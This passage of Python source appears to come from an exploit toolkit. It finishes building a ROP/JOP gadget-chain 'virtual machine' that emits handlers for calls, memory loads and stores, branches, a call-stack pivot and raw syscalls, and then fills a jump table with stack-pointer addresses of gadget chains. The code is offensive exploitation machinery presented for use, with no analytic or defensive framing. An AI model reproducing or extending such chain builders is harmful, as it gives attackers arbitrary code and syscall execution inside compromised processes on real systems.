        self.c.set(tramp_rdi_imm, self.c.addr(self._dispatch_frame_off))

        # Emit handlers (order matches opcode numbers)
        self._emit_call_direct()    # 0  CALL (direct, thin wrappers)
        self._emit_set()            # 1
        self._emit_load()           # 2
        self._emit_store()          # 3
        self._emit_binop(OP_ADD)    # 4
        self._emit_binop(OP_SUB, use_sub=True)  # 5
        self._emit_branch(OP_BEQ)   # 6
        self._emit_branch(OP_BNE)   # 7
        self._emit_branch(OP_BLT)   # 8
        self._emit_halt()            # 9
        if self.call_stack:
            self._emit_call_cs()    # 10 CALLCS (call-stack pivot)
        if self.lk and 'clean_syscall' in self.lk_off:
            self._emit_syscall()    # 11 SYSCALL (raw 4-arg syscall)
            self._emit_syscall5()   # 12 SYSCALL5 (raw 5-arg syscall, R8 via JOP)

        # Fill jump table: each entry is the RSP value for the handler
        # (address of first gadget, including the pop_rdi dummy).
        for op in range(NUM_OPCODES):
            if op in self._handler_offsets:
                handler_rsp = self.c.addr(self._handler_offsets[op])
            else:
                handler_rsp = self.c.addr(self._handler_offsets.get(OP_HALT, 0))
            self.c.set(self._jt_off + op * 8, handler_rsp)

        self._worker_thread = worker_thread
        return self.c.build()
